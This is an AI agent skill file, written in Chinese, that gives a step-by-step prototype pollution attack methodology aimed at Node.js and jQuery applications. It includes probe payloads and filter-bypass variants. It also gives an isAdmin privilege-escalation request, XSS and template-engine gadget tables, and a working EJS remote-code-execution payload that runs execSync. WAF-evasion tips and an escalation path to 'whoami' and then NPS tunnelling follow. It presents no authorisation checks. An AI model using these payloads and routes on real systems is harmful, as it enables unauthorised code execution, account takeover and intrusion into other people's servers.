---
name: prototype-pollution
description: |
  原型链污染（Prototype Pollution）方法学与决策树。覆盖客户端 gadget 链（jQuery $.extend / Lodash _.merge / Object.assign 深合并 sink →
  DOM clobbering / XSS / 客户端 RCE）与服务端 RCE（Express/Lodash/Hapi merge → child_process spawnSync / ejs/pug 模板 RCE / Handlebars）。
  触发场景：看到深拷贝/深合并 API（merge/extend/defaults/assign）、JSON body 含 __proto__ 或 constructor.prototype 键、
  Node.js 后端用 Lodash/express-ejs-layouts/Pug/Handlebars、CTF 原型链题、jsfuzz/PPScan 结果回灌、
  想从只读 sink 升级到 RCE、jQuery 老版本站点 gadget 利用时使用。关键词：prototype pollution、__proto__、
  constructor.prototype、Object.merge、lodash merge、ejs RCE、DOM clobbering。
---

# SKILL: Prototype Pollution — 原型链污染方法学

你处理的是"通过 JSON body 注入 `__proto__` / `constructor.prototype` 键，污染 Object.prototype，让后续所有对象继承被污染属性，从而触发 gadget 链达成 XSS/RCE"。

**核心原则**：先定位**深合并 sink**（不是所有 merge 都可污染——浅合并不中），再判定 sink 语言/框架（Node 服务端有 RCE 上限，前端只有 XSS/DOM），最后选 gadget。盲发 `__proto__` 不污染就退化为无害属性，**必须确认 sink 真深合并 + gadget 真读被污染属性**才有意义。

---

## 0. QUICK START 探测三连

| payload | 反射/副作用 | 含义 |
|---|---|---|
| `{"__proto__":{"polluted":"yes"}}` | 后续新建对象 `{}.polluted === "yes"` | 污染成立 |
| `{"constructor":{"prototype":{"polluted":"yes"}}}` | 同上 | `__proto__` 被过滤时的备用路径 |
| `{"__proto__.polluted":"yes"}`（_qs/PHP 风格） | 同上 | body 是表单/嵌套键解析时 |

**第一发**：发一条污染 payload 到任意接收 JSON 的接口，再让目标**新建对象并回显其某属性**（或触发已知 gadget），看属性是否被继承。

```
POST /api/profile HTTP/1.1
Content-Type: application/json

{"__proto__":{"isAdmin":true},"name":"x"}
```
然后看后续请求（如 `/api/me`）是否 isAdmin 为 true。

---

## 1. sink 定位决策树

```
目标有哪个 merge/extend/assign？
├─ Lodash _.merge / _.mergeWith / _.set / _.setWith（默认版 <4.17.20 可污染）
├─ jQuery $.extend(true, ...)（深合并 <3.4.0 可污染）
├─ Node 内置 Object.assign（浅！不可污染——排除）
│   但手写递归 assign / async merge-deep 可污染
├─ express-ejs-layouts / qs 库（嵌套键解析 → __proto__）
├─ Hapi/Hoek merge / AussieBOM merge
└─ 各框架自带 merge（Defaults/Config merge）

sink 是深合并（recursive）？
├─ 是 → 继续
└─ 否（浅一层 Object.assign）→ 不可污染，换接口

sink 在客户端还是服务端？
├─ 客户端（浏览器 JS）→ 走 client-gadgets.md（XSS/DOM clobbering/越权 UI）
└─ 服务端（Node）→ 走 server-rce.md（child_process/ejs/pug RCE）
```

> **关键**：浅合并（`Object.assign`、`{...a,...b}`）不会沿 `__proto__` 上写——只深递归 merge 会。读源码或盲测时若不确定，发 payload 后查 `Object.prototype.polluted` 是否真变化。

## 2. 污染 payload 变体（绕过滤）

```json
// 基础
{"__proto__":{"x":1}}
// __proto__ 被黑名单
{"constructor":{"prototype":{"x":1}}}
// 键解析（qs/PHP 风格 body）
__proto__[x]=1
constructor[prototype][x]=1
// JSON.parse 不受影响于 __proto__，但手写遍历 assign 才写入 prototype
```

`JSON.parse` 本身**不会**把 `__proto__` 当原型赋值——它只是个普通键。污染发生在**后续手写/库的递归 merge** 时，遍历到 `__proto__` 键并执行 `target[k] = v`，其中 target 子对象的原型被改。所以判定要看 sink 代码，不是 parse。

## 3. 客户端 gadget 路径

| sink | gadget | 效果 |
|---|---|---|
| jQuery `$.extend(true,...)` <3.4.0 | `__proto__` → HTML 渲染时 default tag | XSS |
| jQuery `$.css` 默认值 | 污染 `style` 默认 → 注入 | 弱 |
| Mavo framework | `__proto__` → eval | XSS/RCE |
| DOM clobbering 配合 | `__proto__.innerHTML` | 不直接，配 clobber |
| 浏览器内置（`Object.prototype`） | 多数 gadget 已被现代浏览器修 | 看版本 |

详见 [references/client-gadgets.md](references/client-gadgets.md)。

## 4. 服务端 RCE gadget 路径（Node）

| sink / 框架 | gadget | RCE payload |
|---|---|---|
| Express + `ejs` 渲染 | 污染 `opts.outputFunctionName` | `__proto__.outputFunctionName="a;...;//"` |
| Express + `pug` | 污染 `opts.name` / `block.type` | 编译期代码注入 |
| Express + `Handlebars` | 污染 `allowProtoMethodsByDefault` + helper | 模板 helper 注入 |
| Lodash `_.template` | 污染 `sourceURL` / `variable` | 编译期注入 |
| 任意 sink + `child_process.spawnSync` 被后续调用 | 污染 `shell`/`argv0` | spawn 时执行 |
| `flat` / `minimist` 嵌套解析 | 解析期污染 | 配合上面 gadget |

EJS RCE 一发（前提：sink 已污染 Object.prototype，且某路由 `res.render(ejsTemplate)`）：
```json
{"__proto__":{"outputFunctionName":"a;return global.process.mainModule.require('child_process').execSync('id');var b"}}
```
下一次触发 `res.render` 即执行。

详见 [references/server-rce.md](references/server-rce.md)。

## 5. 确认与影响范围判定

```
污染成立？
├─ 是 → gadget 链是否可达？
│   ├─ 客户端：看页面是否用受影响 sink 渲染我的输入 → 走 XSS 路径
│   └─ 服务端：看是否 res.render(ejs/pug/hbs) 或 child_process → 走 RCE 路径
│       ├─ RCE 可达 → 落地 whoami → 立即转 NPS（回指 remote-cmd-execution / nps-operator）
│       └─ 无 render/无 spawn → 只能污染属性做逻辑越权（isAdmin/role 提权）
└─ 否（sink 浅合并 / 有 __proto__ 过滤）→ 换接口或换 sink
```

## 6. 升级路径

```
确认污染
├─ 客户端 gadget → XSS（回指 payloads-all-the-things/XSS Injection）→ Cookie/CSRF
├─ 服务端 ejs/pug/hbs template → RCE → 落点确认 → NPS 收口
├─ 无 RCE 但可属性污染 → isAdmin/role/price 提权（业务越权）
└─ 污染 → 触发后续 SSRF/SQL（若 gadget 是 request 库 default）
```

---

## 必须避免的坑

1. **浅合并不污染**——`Object.assign`/展开运算符 `{...}` 不沿 `__proto__` 上写。盲发 payload 前确认 sink 是**递归深合并**。
2. **`JSON.parse` 不污染**——它只把 `__proto__` 当普通键。污染发生在**后续递归 assign** 那一步。
3. **现代 Lodash/jQuery 已修**——`_.merge` 4.17.20+ / jQuery 3.4.0+ 屏蔽 `__proto__`。先指纹版本再决定是否死磕。
4. **服务端 RCE 需要触发器**——污染 Object.prototype 本身不执行代码，必须后续有 `res.render` / `spawnSync` / `_.template` 读取被污染属性才会触发。判定时确认该路由真实存在。
5. **EJS payload 含 `;`**——WAF/应用层正则可能拦分号，用 `\x3b` 或模板字符串绕。
6. **`constructor.prototype` 比 `__proto__` 更隐蔽但更脆**——某些手写遍历会跳过 `constructor`，两者都试。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 客户端 gadget 表（jQuery/Mavo/DOM clobbering XSS） | `references/client-gadgets.md` | sink 在浏览器侧，要 XSS/绕前端校验 |
| 服务端 Node RCE（ejs/pug/hbs/lodash.template/child_process） | `references/server-rce.md` | sink 在 Node 服务端，要 RCE |
| 本地 PAT 语料 Prototype Pollution | `../payloads-all-the-things/references/Prototype Pollution/README.md` | 需要更多 gadget 链 / CVE 版本表 |

## 与其他 skill 的关系

- 服务端 RCE 落点后 → `remote-cmd-execution`、`nps-operator`（NPS 收口铁律）
- 客户端 XSS 落点 → `payloads-all-the-things`（XSS Injection）/`php-payload-builder`（若 PHP 栈）
- 合并 sink 常与 JSON 接口相关 → `jwt-oauth-token-attacks`（token 相关属性污染）、`cors-cross-origin-misconfiguration`（CORS 配置类）
- 全方法学路由 → `pentest-playbook`
